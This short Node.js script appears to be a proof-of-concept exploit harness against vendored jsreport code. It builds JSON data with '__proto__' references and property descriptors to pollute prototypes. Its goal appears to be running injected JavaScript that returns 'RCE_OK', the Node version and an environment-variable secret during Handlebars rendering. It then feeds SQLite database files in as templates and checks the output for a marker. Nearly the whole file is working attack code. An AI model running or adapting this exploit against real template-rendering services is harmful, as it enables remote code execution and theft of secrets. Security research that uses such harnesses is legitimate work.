const fs = require('fs');
const resolveReferences = require('./vendor-jsreport/resolveReferences.js');
const engineFactory = require('./vendor-jsreport/handlebarsEngine.js');

const CODE = 'return "RCE_OK:" + process.version + ":" + (process.env.FAKE_JSREPORT_PW || "noenv")';
const mkdata = () => resolveReferences(JSON.parse(JSON.stringify({
  $id:'1', name:{ $ref:'__proto__' }, arr:[1],
  dCode:{ value: CODE, writable:true, configurable:true },
  dLen:{ value: 1, writable:true, configurable:true }
})));

process.env.FAKE_JSREPORT_PW = 'deadbeefcafe';
for (const f of ['db/scores.db','db/scores.db-wal']) {
  const content = fs.readFileSync(f, 'utf8');       // exactly what loadTemplate() does
  process.stdout.write(`\n=== ${f} (utf8 len ${content.length}) ===\n`);
  try {
    const out = engineFactory(content, {})({}, mkdata());
    const s = String(out);
    const m = s.match(/\[\[\[[\s\S]{0,200}?\]\]\]/);
    console.log('  rendered OK, output len', s.length);
    console.log('  MARKER:', m ? m[0] : '(no marker found)');
  } catch (e) {
    console.log('  ERROR:', e.message.split('\n')[0].slice(0,220));
  }
}
